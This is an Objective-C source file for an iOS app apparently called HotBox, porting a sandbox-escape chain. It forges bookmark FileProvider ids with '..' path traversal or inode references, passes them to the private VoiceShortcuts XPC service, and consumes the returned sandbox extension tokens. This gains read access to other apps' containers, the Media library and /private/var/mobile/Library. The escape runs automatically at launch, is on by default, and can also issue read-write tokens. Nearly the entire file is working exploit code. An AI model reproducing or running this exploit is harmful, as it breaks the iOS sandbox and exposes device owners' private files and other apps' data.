//
//  HBEscape.m
//  HotBox
//
//  Probe port of the hotd0g chain (lostfnm), adapted to run inside
//  the container process, with the Library root added and with a state model
//  the SwiftUI layer can observe.
//

#import "HBEscape.h"
#import "HBBookmark.h"

#import <dlfcn.h>
#import <objc/runtime.h>
#import <unistd.h>
#include <sys/stat.h>

// Private libSystem entry points. Present since iOS 9; declared here because
// they are not in the public SDK headers.
extern int64_t sandbox_extension_consume(const char *token);
extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);

NSString *const HBRootContainers = @"/private/var/mobile/Containers";
NSString *const HBRootMedia = @"/private/var/mobile/Media";
NSString *const HBRootLibrary = @"/private/var/mobile/Library";

NSNotificationName const HBEscapeDidChangeNotification = @"HBEscapeDidChangeNotification";

static NSString *const kHBCarrierDefaultsKey = @"HBCarrierBookmark";
static NSString *const kHBExtensionClass = @"com.apple.app-sandbox.read-write";
static const NSUInteger kHBMaxLogLines = 400;
static const NSTimeInterval kHBResolveTimeout = 6.0;
static const NSTimeInterval kHBAutoResolveTimeout = 2.5;

@class FPSandboxingURLWrapper;

@protocol HBVoiceShortcutManagerXPCInterface <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper,
                                      NSData *unused,
                                      NSError *error))reply;
@end

@interface HBEscape ()
- (instancetype)initPrivate;
@end

#pragma mark - Root status

@implementation HBEscapeRootStatus
- (NSString *)description {
    return [NSString stringWithFormat:@"<%@ granted=%d before=%d %@>",
            self.path, self.granted, self.readableBefore, self.message ?: @""];
}
@end

#pragma mark - Escape

@implementation HBEscape {
    NSXPCConnection *_connection;
    id<HBVoiceShortcutManagerXPCInterface> _proxy;
    NSData *_carrier;
    NSMutableArray<NSString *> *_log;
    NSMutableDictionary<NSString *, HBEscapeRootStatus *> *_status;
    NSMutableArray<NSString *> *_order;
    NSLock *_lock;
    NSTimeInterval _resolveTimeout;
}

+ (HBEscape *)shared {
    static HBEscape *shared;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        shared = [[HBEscape alloc] initPrivate];
    });
    return shared;
}

- (instancetype)initPrivate {
    self = [super init];
    if (self) {
        _log = [NSMutableArray array];
        _status = [NSMutableDictionary dictionary];
        _order = [NSMutableArray array];
        _lock = [[NSLock alloc] init];
        _resolveTimeout = kHBResolveTimeout;
        for (NSString *path in [HBEscape seedRoots]) {
            HBEscapeRootStatus *entry = [HBEscapeRootStatus new];
            entry.path = path;
            entry.readableBefore = access(path.fileSystemRepresentation, R_OK) == 0;
            _status[path] = entry;
            [_order addObject:path];
        }
    }
    return self;
}

+ (NSArray<NSString *> *)seedRoots {
    return @[ HBRootContainers, HBRootMedia, HBRootLibrary ];
}

/// Everything under /private/var/mobile that exists. Only meaningful after at
/// least one grant, because before that the sandbox hides the listing.
+ (NSArray<NSString *> *)discoveredRoots {
    NSString *mobile = @"/private/var/mobile";
    NSMutableArray *paths = [NSMutableArray array];
    NSArray *children = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:mobile error:nil];
    for (NSString *name in children) {
        if ([name hasPrefix:@"."]) continue;
        NSString *full = [mobile stringByAppendingPathComponent:name];
        BOOL isDir = NO;
        if ([[NSFileManager defaultManager] fileExistsAtPath:full isDirectory:&isDir] && isDir) {
            [paths addObject:full];
        }
    }
    return paths;
}

+ (NSArray<NSString *> *)rootPaths {
    NSMutableArray *all = [[self seedRoots] mutableCopy];
    for (NSString *path in [self discoveredRoots]) {
        if (![all containsObject:path]) [all addObject:path];
    }
    return all;
}

#pragma mark Log

- (void)appendLog:(NSString *)line {
    if (!line.length) return;

    NSString *stamped = [NSString stringWithFormat:@"%@ %@",
                         [NSDateFormatter localizedStringFromDate:NSDate.date
                                                        dateStyle:NSDateFormatterNoStyle
                                                        timeStyle:NSDateFormatterMediumStyle],
                         line];
    NSLog(@"[HotBox] %@", line);

    [_lock lock];
    [_log addObject:stamped];
    while (_log.count > kHBMaxLogLines) {
        [_log removeObjectAtIndex:0];
    }
    [_lock unlock];

    dispatch_async(dispatch_get_main_queue(), ^{
        [NSNotificationCenter.defaultCenter postNotificationName:HBEscapeDidChangeNotification
                                                          object:nil];
    });
}

- (NSArray<NSString *> *)logLines {
    [_lock lock];
    NSArray *copy = [_log copy];
    [_lock unlock];
    return copy;
}

- (void)clearLog {
    [_lock lock];
    [_log removeAllObjects];
    [_lock unlock];
    dispatch_async(dispatch_get_main_queue(), ^{
        [NSNotificationCenter.defaultCenter postNotificationName:HBEscapeDidChangeNotification
                                                          object:nil];
    });
}

- (NSArray<HBEscapeRootStatus *> *)rootStatuses {
    [_lock lock];
    NSMutableArray *rows = [NSMutableArray array];
    for (NSString *path in _order) {
        HBEscapeRootStatus *entry = _status[path];
        if (entry) [rows addObject:entry];
    }
    [_lock unlock];
    return rows;
}

- (void)setStatus:(HBEscapeRootStatus *)entry granted:(BOOL)granted message:(NSString *)message {
    [_lock lock];
    entry.granted = granted;
    entry.message = message;
    [_lock unlock];

    dispatch_async(dispatch_get_main_queue(), ^{
        [NSNotificationCenter.defaultCenter postNotificationName:HBEscapeDidChangeNotification
                                                          object:nil];
    });
}

#pragma mark Carrier

+ (NSURL *)carrierFileURL {
    NSURL *docs = [[NSFileManager defaultManager] URLsForDirectory:NSDocumentDirectory
                                                         inDomains:NSUserDomainMask].firstObject;
    return [docs URLByAppendingPathComponent:@"HBCarrier.bookmark"];
}

+ (void)writeCarrierFile:(NSData *)data {
    NSURL *url = [self carrierFileURL];
    if (!url) return;
    if (data.length) {
        [data writeToURL:url atomically:YES];
    } else {
        [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    }
}

+ (nullable NSData *)carrierFromFile {
    NSURL *url = [self carrierFileURL];
    return url ? [NSData dataWithContentsOfURL:url] : nil;
}

- (nullable NSData *)storedCarrierBookmark {
    NSData *data = [HBEscape carrierFromFile];
    if (!data.length) {
        data = [NSUserDefaults.standardUserDefaults dataForKey:kHBCarrierDefaultsKey];
    }
    if (data.length && hb_bookmark_has_fpid(data.bytes, data.length)) {
        return data;
    }
    return nil;
}

- (BOOL)hasCarrier {
    if (_carrier.length) return YES;
    return [self storedCarrierBookmark].length > 0;
}

- (NSString *)carrierPath {
    NSData *data = _carrier ?: [self storedCarrierBookmark];
    if (!data.length) return nil;

    BOOL stale = NO;
    NSURL *url = [NSURL URLByResolvingBookmarkData:data
                                           options:0
                                     relativeToURL:nil
                               bookmarkDataIsStale:&stale
                                             error:nil];
    return url.path;
}

- (BOOL)storeCarrierBookmark:(NSData *)bookmark error:(NSString **)error {
    if (!bookmark.length || !hb_bookmark_is_bookmark(bookmark.bytes, bookmark.length)) {
        if (error) *error = @"不是有效的 bookmark 数据";
        return NO;
    }
    if (!hb_bookmark_has_fpid(bookmark.bytes, bookmark.length)) {
        if (error) *error = @"这个文件夹没有 FileProvider id，换一个「我的 iPhone」下的普通文件夹";
        return NO;
    }

    char *fpid = NULL;
    if (hb_bookmark_get_fpid(bookmark.bytes, bookmark.length, &fpid) && fpid) {
        [self appendLog:[NSString stringWithFormat:@"载体已设置：%s", fpid]];
        free(fpid);
    }

    _carrier = [bookmark copy];
    [NSUserDefaults.standardUserDefaults setObject:bookmark forKey:kHBCarrierDefaultsKey];
    [NSUserDefaults.standardUserDefaults synchronize];
    [HBEscape writeCarrierFile:bookmark];
    [self appendLog:[NSString stringWithFormat:@"载体已写入磁盘：%@",
                     [HBEscape carrierFileURL].path.lastPathComponent]];
    return YES;
}

- (BOOL)adoptSelfCarrier {
    NSURL *home = [NSURL fileURLWithPath:NSHomeDirectory() isDirectory:YES];
    NSError *err = nil;
    NSData *bookmark = [home bookmarkDataWithOptions:0
                       includingResourceValuesForKeys:nil
                                        relativeToURL:nil
                                              error:&err];
    if (!bookmark.length) {
        [self appendLog:[NSString stringWithFormat:@"自带载体失败：%@", err.localizedDescription ?: @"无法为沙盒根生成 bookmark"]];
        return NO;
    }

    _carrier = [bookmark copy];
    [NSUserDefaults.standardUserDefaults setObject:bookmark forKey:kHBCarrierDefaultsKey];
    [NSUserDefaults.standardUserDefaults synchronize];
    [HBEscape writeCarrierFile:bookmark];

    if (hb_bookmark_is_bookmark(bookmark.bytes, bookmark.length)) {
        char *fpid = NULL;
        if (hb_bookmark_get_fpid(bookmark.bytes, bookmark.length, &fpid) && fpid) {
            [self appendLog:[NSString stringWithFormat:@"自带载体就绪：%s", fpid]];
            free(fpid);
        } else {
            [self appendLog:@"自带载体就绪（无 FileProvider id，直接重写）"];
        }
    } else {
        [self appendLog:@"自带载体就绪（非 book 格式，直接重写）"];
    }
    return YES;
}

- (void)forgetAll {
    [_lock lock];
    [_status removeAllObjects];
    [_order removeAllObjects];
    [_lock unlock];

    _carrier = nil;
    [NSUserDefaults.standardUserDefaults removeObjectForKey:kHBCarrierDefaultsKey];
    [NSUserDefaults.standardUserDefaults synchronize];
    [HBEscape writeCarrierFile:nil];

    [self clearLog];
    [self appendLog:@"记忆已清除：载体、根状态与日志"];
    [[NSNotificationCenter defaultCenter] postNotificationName:@"HBEscapeDidChangeNotification" object:nil];
}

- (void)clearCarrier {
    _carrier = nil;
    [NSUserDefaults.standardUserDefaults removeObjectForKey:kHBCarrierDefaultsKey];
    [HBEscape writeCarrierFile:nil];
    [self appendLog:@"载体已清除"];
}

#pragma mark XPC

- (BOOL)isConnected {
    return _proxy != nil;
}

- (BOOL)prepareIfNeeded {
    @synchronized (self) {
        if (_proxy) return YES;

        if (!_carrier.length) {
            _carrier = [self storedCarrierBookmark];
            [self appendLog:_carrier.length
                ? [NSString stringWithFormat:@"启动时读到载体：%@", self.carrierPath ?: @"?"]
                : @"启动时没有读到载体"];
        }
        if (!_carrier.length) {
            [self appendLog:@"没有现成 bookmark，改用沙盒根自带的"];
            [self adoptSelfCarrier];
        }

        dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
               RTLD_NOW);

        Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
        if (!protocol) {
            // Deliberately no version check: if the system stops exporting that
            // protocol name, keep going with our own declaration of the same
            // selector and let the daemon's reply decide.
            protocol = @protocol(HBVoiceShortcutManagerXPCInterface);
            [self appendLog:@"系统没导出 VCVoiceShortcutManagerXPCInterface，改用本地声明的方法签名继续尝试"];
        }

        SEL initWithMachService = NSSelectorFromString(@"initWithMachServiceName:options:");
        if (![NSXPCConnection instancesRespondToSelector:initWithMachService]) {
            [self appendLog:@"NSXPCConnection 不接受 mach service（签名档位问题）"];
            return NO;
        }

#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
        _connection = [[NSXPCConnection alloc] performSelector:initWithMachService
                                                    withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                                    withObject:nil];
#pragma clang diagnostic pop

        if (!_connection) {
            [self appendLog:@"无法创建 XPC 连接"];
            return NO;
        }

        __weak typeof(self) weakSelf = self;
        _connection.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
        _connection.invalidationHandler = ^{
            [weakSelf appendLog:@"XPC 连接已失效"];
        };
        _connection.interruptionHandler = ^{
            [weakSelf appendLog:@"XPC 连接被中断（通常是签名档位不对）"];
        };

        [_connection resume];

        _proxy = [_connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
            [weakSelf appendLog:[NSString stringWithFormat:@"XPC 错误：%@ (%ld)",
                                 error.domain, (long)error.code]];
        }];

        if (!_proxy) {
            [self appendLog:@"拿不到远程代理"];
            return NO;
        }

        [self appendLog:@"已连接 VoiceShortcuts"];
        return YES;
    }
}

#pragma mark Forging

/// The item each root needs, exactly as hotd0g builds them.
static NSArray<NSString *> *HBItemsForTarget(NSString *target) {
    NSString *media = @"/private/var/mobile/Media";
    NSString *containers = @"/private/var/mobile/Containers";

    // hotd0g climbs out of PhotosFileProvider's own tree: four levels land on
    // /private/var/mobile, so Containers is reached with "../../../../" and Media
    // with "../../../../../Media".
    if ([target isEqualToString:containers]) return @[@"../../../../"];
    if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        return @[[@"../../../../" stringByAppendingString:
                  [target substringFromIndex:containers.length + 1]]];
    }
    if ([target isEqualToString:media]) return @[@"../../../../../Media"];
    if ([target hasPrefix:[media stringByAppendingString:@"/"]]) {
        return @[[@"../../../../../Media" stringByAppendingString:
                  [target substringFromIndex:media.length]]];
    }
    return @[];
}

/// FileProvider's helper daemon answers "Couldn't communicate with a helper
/// application" when it is restarting or busy. That is a miss, not a refusal, so
/// the whole candidate set is worth repeating after a short pause.
static BOOL HBIsTransientError(NSError *error) {
    NSString *text = error.localizedDescription.lowercaseString ?: @"";
    return [text containsString:@"communicate with a helper"]
        || [text containsString:@"helper application"]
        || [text containsString:@"interrupted"]
        || [text containsString:@"connection invalid"];
}

static NSString *HBNormalizePath(NSString *path) {
    if ([path hasPrefix:@"/var/"]) {
        return [@"/private" stringByAppendingString:path];
    }
    return path;
}

#pragma mark Grant

- (BOOL)grantRoot:(NSString *)rawPath {
    NSString *target = HBNormalizePath(rawPath);
    HBEscapeRootStatus *entry = nil;
    for (HBEscapeRootStatus *row in self.rootStatuses) {
        if ([row.path isEqualToString:target]) {
            entry = row;
            break;
        }
    }
    if (!entry) {
        entry = [HBEscapeRootStatus new];
        entry.path = target;
        [_lock lock];
        _status[target] = entry;
        [_order addObject:target];
        [_lock unlock];
    }
    entry.readableBefore = access(target.fileSystemRepresentation, R_OK) == 0;

    @synchronized (self) {
        if (![self prepareIfNeeded]) {
            [self setStatus:entry granted:NO message:@"未连接"];
            return NO;
        }

        NSData *carrier = _carrier;
        char *fpidTemplate = NULL;
        if (!carrier.length || !hb_bookmark_get_fpid(carrier.bytes, carrier.length, &fpidTemplate)) {
            [self appendLog:@"载体里没有 fpid 记录"];
            [self setStatus:entry granted:NO message:@"载体无效"];
            free(fpidTemplate);
            return NO;
        }

        NSString *template = @(fpidTemplate);
        free(fpidTemplate);

        NSArray<NSString *> *parts = [template componentsSeparatedByString:@"/"];
        if (parts.count < 4) {
            [self appendLog:@"载体 id 结构异常"];
            [self setStatus:entry granted:NO message:@"载体 id 异常"];
            return NO;
        }
        NSString *blob = parts[1];

        [self appendLog:[NSString stringWithFormat:@"目标 %@（授权前可读=%d）",
                         target, entry.readableBefore]];

        // Two independent ways in:
        //  1. PhotosFileProvider + ".." traversal: works for Containers and Media.
        //  2. LocalStorage + fid=<inode>: the provider turns the inode back into
        //     a real path with fsgetpath and hands over that file. This is how
        //     /private/var/mobile/Library is reached.
        BOOL isLibrary = [target hasSuffix:@"/Library"];
        NSMutableArray<NSArray<NSString *> *> *traversals = [NSMutableArray array];
        for (NSString *item in HBItemsForTarget(target)) {
            [traversals addObject:@[@"com.apple.mobileslideshow.PhotosFileProvider", item]];
        }

        NSArray<NSString *> *fidPair = nil;
        struct stat st;
        if (stat(target.fileSystemRepresentation, &st) == 0) {
            fidPair = @[@"com.apple.FileProvider.LocalStorage",
                        [NSString stringWithFormat:@"fid=%llu", (unsigned long long)st.st_ino]];
            [self appendLog:[NSString stringWithFormat:@"%@ inode=%llu，用 LocalStorage fid 解析",
                             target, (unsigned long long)st.st_ino]];
        } else {
            [self appendLog:[NSString stringWithFormat:@"%@ stat 失败，跳过 fid 方式", target]];
        }

        // Containers and Media go through traversal first — it is the proven path
        // and does not touch the helper. Library has no traversal, so it tries fid.
        NSMutableArray<NSArray<NSString *> *> *candidates = [NSMutableArray array];
        if (isLibrary) {
            if (fidPair) [candidates addObject:fidPair];
            [candidates addObjectsFromArray:traversals];
        } else {
            [candidates addObjectsFromArray:traversals];
            if (fidPair) [candidates addObject:fidPair];
        }

        NSString *lastFailure = @"resolve 失败";
        for (NSInteger round = 0; round < 3; round++) {
            BOOL transient = NO;

            for (NSArray<NSString *> *pair in candidates) {
                if (pair.count != 2) continue;
                NSString *provider = pair[0];
                NSString *relative = pair[1];

                NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//%@", blob, provider, relative];

                uint8_t *forged = NULL;
                size_t forgedLen = 0;
                if (!hb_bookmark_replace_fpid(carrier.bytes, carrier.length, fpid.UTF8String,
                                              &forged, &forgedLen)) {
                    lastFailure = @"bookmark 改写失败";
                    continue;
                }

                NSData *forgedData = [NSData dataWithBytesNoCopy:forged length:forgedLen freeWhenDone:YES];

                for (NSInteger attempt = 0; attempt < 2; attempt++) {
                    __block FPSandboxingURLWrapper *wrapper = nil;
                    __block NSError *replyError = nil;
                    dispatch_semaphore_t sema = dispatch_semaphore_create(0);

                    [_proxy resolveBookmarkData:forgedData
                                     completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
                        wrapper = w;
                        replyError = e;
                        dispatch_semaphore_signal(sema);
                    }];

                    long wait = dispatch_semaphore_wait(sema,
                                dispatch_time(DISPATCH_TIME_NOW, (int64_t)(_resolveTimeout * NSEC_PER_SEC)));
                    if (wait) {
                        lastFailure = @"resolve 超时";
                        transient = YES;
                        continue;
                    }

                    if (!wrapper) {
                        lastFailure = [NSString stringWithFormat:@"%@（%@）",
                                       replyError.localizedDescription ?: @"无 wrapper",
                                       relative.lastPathComponent];
                        if (replyError && HBIsTransientError(replyError)) transient = YES;
                        continue;
                    }

                    NSString *resolved = nil;
                    NSData *scope = nil;
                    @try {
                        resolved = [[(id)wrapper valueForKey:@"url"] path];
                        scope = [(id)wrapper valueForKey:@"scope"];
                    } @catch (NSException *exception) {
                        lastFailure = [NSString stringWithFormat:@"wrapper 异常：%@", exception.reason];
                        continue;
                    }

                    int64_t handle = -1;
                    if (scope.length) {
                        NSMutableData *token = [scope mutableCopy];
                        uint8_t nul = 0;
                        [token appendBytes:&nul length:1];
                        handle = sandbox_extension_consume(token.bytes);
                    }

                    BOOL readable = access(target.fileSystemRepresentation, R_OK) == 0;
                    if (handle < 0 || !readable) {
                        lastFailure = [NSString stringWithFormat:@"%@（可读=%d，handle=%lld）",
                                       resolved.lastPathComponent ?: relative.lastPathComponent,
                                       readable, handle];
                        [self appendLog:[NSString stringWithFormat:@"%@ 解析为 %@ 但不可读（handle=%lld），换下一组",
                                         target, resolved ?: @"?", handle]];
                        continue;
                    }

                    [self appendLog:[NSString stringWithFormat:@"%@ 经 %@ 解析为 %@，可读=1%@",
                                     target, provider.lastPathComponent, resolved ?: @"?",
                                     round ? [NSString stringWithFormat:@"（第 %ld 轮重试）", (long)(round + 1)] : @""]];
                    [self setStatus:entry
                            granted:YES
                            message:round ? @"已授权（重试成功）" : @"已授权"];
                    return YES;
                }
            }

            if (round < 2 && transient) {
                NSTimeInterval pause = 0.5 * (round + 1);
                [self appendLog:[NSString stringWithFormat:@"helper 没应答（瞬时），%.1fs 后整组重试（第 %ld 轮）",
                                 pause, (long)(round + 2)]];
                usleep((useconds_t)(pause * 1000000));
                continue;
            }
            break;
        }

        BOOL helperDown = [lastFailure containsString:@"communicate with a helper"]
                       || [lastFailure containsString:@"helper application"];
        [self appendLog:[NSString stringWithFormat:@"%@ 未打通：%@%@",
                         target, lastFailure,
                         helperDown ? @"（helper 三次都没应答，稍后重跑多半能过）" : @""]];
        [self setStatus:entry granted:NO
                 message:helperDown ? @"helper 没应答（瞬时）" : lastFailure];
        return NO;
    }
}

- (NSInteger)grantAllRoots {
    NSMutableArray *targets = [[HBEscape seedRoots] mutableCopy];
    NSInteger granted = 0;

    // Open the three first: that is what makes the rest of /private/var/mobile
    // listable, so the second pass can find every directory hotd0g can reach.
    for (NSString *path in targets) {
        if ([self grantRoot:path]) granted++;
    }
    for (NSString *path in [HBEscape discoveredRoots]) {
        if (![targets containsObject:path]) {
            [targets addObject:path];
            if ([self grantRoot:path]) granted++;
        }
    }

    // Anything below a granted root is in reach already; count it so the total
    // reflects what is actually readable.
    for (NSString *path in targets) {
        HBEscapeRootStatus *entry = nil;
        for (HBEscapeRootStatus *row in self.rootStatuses) {
            if ([row.path isEqualToString:path]) { entry = row; break; }
        }
        if (!entry || entry.granted) continue;
        if (access(path.fileSystemRepresentation, R_OK) == 0) {
            [self setStatus:entry granted:YES message:@"已覆盖，可读"];
            [self appendLog:[NSString stringWithFormat:@"%@ 已被覆盖，可读=1", path]];
            granted++;
        }
    }

    [self appendLog:[NSString stringWithFormat:@"授权完成：%ld/%lu 个根",
                     (long)granted, (unsigned long)targets.count]];
    return granted;
}

- (nullable NSString *)issueTokenForPath:(NSString *)rawPath {
    NSString *path = HBNormalizePath(rawPath);

    NSString *root = nil;
    for (NSString *candidate in [HBEscape rootPaths]) {
        if ([path isEqualToString:candidate] || [path hasPrefix:[candidate stringByAppendingString:@"/"]]) {
            root = candidate;
            break;
        }
    }
    if (!root) {
        [self appendLog:[NSString stringWithFormat:@"无法为 %@ 签发令牌：不在三个根内", path]];
        return nil;
    }
    if (access(path.fileSystemRepresentation, R_OK) != 0) {
        [self appendLog:[NSString stringWithFormat:@"%@ 当前不可读，先授权再签发", path]];
        return nil;
    }

    char *token = sandbox_extension_issue_file(kHBExtensionClass.UTF8String,
                                               path.fileSystemRepresentation, 0);
    if (!token) {
        [self appendLog:@"签发令牌失败"];
        return nil;
    }

    NSString *result = @(token);
    free(token);
    return result;
}

#pragma mark Startup

- (void)startAutomatic {
    // Enabled by default; the switch only exists so the feature can be muted.
    NSNumber *enabled = [NSUserDefaults.standardUserDefaults objectForKey:@"HBEnabled"];
    if (enabled && !enabled.boolValue) {
        [self appendLog:@"HotBox 逃逸已关闭（可在设置里重新打开）"];
        return;
    }

    _carrier = [self storedCarrierBookmark];
    if (!_carrier.length) {
        [self appendLog:@"首次启动：使用沙盒根自带 bookmark"];
        [self adoptSelfCarrier];
    }

    [self appendLog:[NSString stringWithFormat:@"容器启动，载体 %@", self.carrierPath ?: @"?"]];
    _resolveTimeout = kHBAutoResolveTimeout;
    [self grantAllRoots];
    _resolveTimeout = kHBResolveTimeout;
}

@end
